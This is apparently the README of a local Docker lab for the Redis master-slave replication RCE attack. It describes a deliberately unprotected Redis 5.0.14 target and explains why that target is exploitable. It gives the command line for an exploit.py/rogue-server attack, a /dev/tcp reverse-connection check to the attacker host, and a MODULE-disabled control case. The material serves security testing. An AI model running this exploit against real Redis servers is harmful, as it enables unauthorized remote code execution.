# 本地 Docker 主从复制测试环境

## 环境拓扑

```
                ┌───────────────────────────────────────────────────┐
                │  宿主机 (192.168/172.19.0.1 网关)                  │
                │   ┌─────────────────────────────────────────┐     │
                │   │ 攻击者: rogue_server.py + exploit.py     │     │
                │   │ 监听 0.0.0.0:21000 (rogue)              │     │
                │   └─────────────────────────────────────────┘     │
                │            ▲ 正向连接 6380   ▲ 反向连接 21000      │
                └────────────┼─────────────────┼─────────────────────┘
                             │                 │
   docker network redis_redisnet (172.19.0.0/16)
   ┌──────────────────────┐        ┌──────────────────────┐
   │ redis-master (172.19.0.2)     │ redis-slave (172.19.0.3)
   │ 目标/被攻击 Redis     │        │ 演示正常主从复制      │
   │ Redis 5.0.14          │◄───────│ SLAVEOF redis-master   │
   │ protected-mode no     │  复制   │ 6379                   │
   │ 无密码                │        │                        │
   │ 宿主机映射 6380:6379  │        │ 宿主机映射 6381:6379    │
   └──────────────────────┘        └──────────────────────┘
```

| 容器 | 角色 | 镜像 | 宿主机端口 | 容器端口 |
|---|---|---|---|---|
| redis-master | **攻击目标** + 正常主节点 | redis:5.0.14 | 6380 | 6379 |
| redis-slave | 演示正常主从复制的从节点 | redis:5.0.14 | 6381 | 6379 |

## 为什么这个环境可被攻击

- **版本**：Redis 5.0.14，`MODULE LOAD` 可用（4.0+ 引入），模块命令默认未禁用。
- **protected-mode no**：允许非环回连接。
- **无密码**：可直接连入。
- **dir=/data、/tmp 可写**：redis 用户(uid 999)可写，可用于落盘 `.so`。
- **容器可反向连接宿主机**：通过网关 `172.19.0.1`（即 `--lhost`）。验证命令见下。

> 注意：redis-server 以 uid=999 的 redis 用户运行（非 root）。`system.exec` 的 RCE 权限即该用户权限（`uid=999(redis)`）。这也是真实环境中最常见的部署形态。

## 一键脚本

| 脚本 | 作用 |
|---|---|
| `scripts/start.sh` | 拉起 redis-master 与 redis-slave |
| `scripts/stop.sh` | 停止并移除容器 |
| `scripts/reset.sh` | 停止 + 删除数据卷 + 重新启动 |
| `scripts/verify.sh` | 验证主从复制状态 |

## 使用

```bash
# 启动
bash scripts/start.sh

# 验证环境
bash scripts/verify.sh
# 期望输出:
#   [master] role:master connected_slaves:1
#   [slave]  role:slave master_link_status:up

# 进入攻击 (见 docs/05-usage.md)
python3 src/exploit.py --rhost 127.0.0.1 --rport 6380 \
  --lhost 172.19.0.1 --lbind 0.0.0.0 --lport 21000 \
  --target-dir /tmp --cmd id

# 停止
bash scripts/stop.sh
```

## 验证命令（手动）

```bash
# 目标版本
docker exec redis-master redis-cli INFO server | grep redis_version

# 主从复制状态
docker exec redis-slave  redis-cli INFO replication | grep -E "role|master_link_status"
docker exec redis-master redis-cli INFO replication | grep -E "role|connected_slaves"

# 容器能否反向连接宿主机 rogue (攻击前提)
docker exec redis-master bash -c "echo TEST > /dev/tcp/172.19.0.1/21000"
```

## 失败场景环境（可选）

`docs/05-usage.md` 中验证"MODULE 被禁用时利用失败"用的临时容器：

```bash
docker run -d --rm --name redis-nomod --network redis_redisnet \
  -p 6382:6379 redis:5.0.14 \
  redis-server --protected-mode no --rename-command MODULE ""
```
